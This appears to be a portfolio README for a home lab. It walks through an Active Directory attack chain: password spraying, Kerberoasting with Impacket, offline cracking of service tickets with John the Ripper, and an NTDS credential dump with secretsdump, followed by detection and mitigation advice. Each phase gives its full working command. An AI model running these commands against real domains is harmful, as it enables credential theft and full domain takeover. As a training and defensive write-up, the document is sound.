# 🔥 Active Directory Attack Lab – Kerberoasting to Domain Compromise

---

## 📌 Overview

This project demonstrates a full Active Directory attack chain from initial access to complete domain compromise using Kerberoasting.

The lab simulates a real-world red team scenario where weak credentials and misconfigured service accounts are exploited to escalate privileges.

---

## 🔄 Attack Flow

Low Privileged User
⬇
Password Spraying
⬇
User Enumeration
⬇
SPN Discovery
⬇
Kerberoasting (TGS Extraction)
⬇
Offline Password Cracking
⬇
Service Account Compromise
⬇
Privilege Escalation
⬇
Domain Compromise (NTDS Dump)

---

## 🛠️ Lab Setup

### 🖥️ Environment

* Domain Controller: Windows Server 2022
* Domain: corp.local
* Attacker Machine: Kali Linux
* Tools: Impacket, CrackMapExec, John the Ripper

---

### 🌐 Network Configuration

* DC IP: 192.168.10.10
* Kali IP: 192.168.10.30
* Network: Host-Only + NAT

---

### 👤 Domain Users

* john → Low privilege user
* svc_account → Service account (SPN enabled)

---

📸 Setup Screenshots:
`Screenshots/Phase-0-Lab-Setup/`

---

## ⚔️ Attack Phases

---

### 🔹 Phase 1: Initial Access (Password Spraying)

This phase identifies valid credentials by testing a common password across multiple users.

```bash
crackmapexec smb 192.168.10.10 -u users.txt -p Password123 --continue-on-success
```

✅ Valid Credentials:

```
corp.local\john : Password123
```

📸 Screenshots:
`Screenshots/Phase-1-Initial-Access/`

---

### 🔹 Phase 2: Enumeration

This phase gathers domain user information using LDAP queries.

```bash
impacket-GetADUsers corp.local/john:Password123 -dc-ip 192.168.10.10 -all
```

🔍 Key Finding:

* Identified **svc_account** (service account)

📸 Screenshots:
`Screenshots/Phase-2-Enumeration/`

---

### 🔹 Phase 3: Kerberoasting

This phase extracts Kerberos service tickets (TGS) for service accounts with SPNs.

```bash
impacket-GetUserSPNs corp.local/john:Password123 -dc-ip 192.168.10.10 -request
```

💥 Extracted TGS hash:

```
$krb5tgs$23$svc_account$...
```

📸 Screenshots:
`Screenshots/Phase-3-Kerberoasting/`

![Kerberoasting](Screenshots/Phase-3-Kerberoasting/2-hash-extraction.png)

---

### 🔹 Phase 4: Password Cracking

The extracted Kerberos ticket is cracked offline using John the Ripper.

```bash
john --format=krb5tgs hash.txt
```

✅ Cracked Credentials:

```
svc_account : Service@123
```

📸 Screenshots:
`Screenshots/Phase-4-Cracking/`

![Cracked Password](Screenshots/Phase-4-Cracking/2-cracked-password.png)

---

### 🔹 Phase 5: Post-Exploitation

Validated credentials and enumerated accessible resources.

```bash
crackmapexec smb 192.168.10.10 -u svc_account -p 'Service@123'
```

✔ Valid access confirmed
✔ SMB shares enumerated

📸 Screenshots:
`Screenshots/Phase-5-Post-Exploitation/`

---

### 🔹 Phase 6: Privilege Escalation & Domain Compromise

Simulated privilege escalation and extracted domain credentials.

```bash
impacket-secretsdump corp.local/svc_account:'Service@123'@192.168.10.10
```

💀 Extracted:

* Administrator hash
* Domain user hashes
* NTDS.dit data

📸 Screenshots:
`Screenshots/Phase-6-Privilege-Escalation/`

![Secrets Dump](Screenshots/Phase-6-Privilege-Escalation/3-secretsdump.png)

---

## 🎯 Attacker Perspective

From a low-privileged domain user, I was able to:

* Identify a service account with an SPN
* Extract its Kerberos ticket
* Crack the password offline
* Gain authenticated access
* Escalate privileges to Domain Admin
* Dump all domain credentials

---

## 💥 Impact

* Full Active Directory compromise
* Credential exposure across the domain
* Potential for lateral movement and persistence
* Complete control over domain infrastructure

---

## 🛡️ Detection & Mitigation

### 🚨 Detection

* Monitor Event ID **4769** (Kerberos TGS requests)
* Detect abnormal spikes in service ticket requests
* Identify unusual service account activity
* Monitor suspicious authentication behavior

---

### 🛑 Mitigation

* Use **Group Managed Service Accounts (gMSA)**
* Enforce strong passwords (20+ characters)
* Rotate service account credentials regularly
* Remove unnecessary SPNs
* Apply least privilege principles
* Disable RC4 encryption and enforce AES

---

## 💼 Why This Project Matters

This project demonstrates hands-on experience with real-world Active Directory attack techniques used in red team operations, along with an understanding of defensive strategies.

---

## 🚀 Future Enhancements

* Pass-the-Hash attacks
* BloodHound attack path analysis
* Lateral movement techniques
* Persistence mechanisms

---

## ✅ Conclusion

This lab highlights how a single weak service account can lead to complete Active Directory compromise when combined with Kerberoasting and privilege escalation techniques.

---

## 🧑‍💻 Author

cybe07
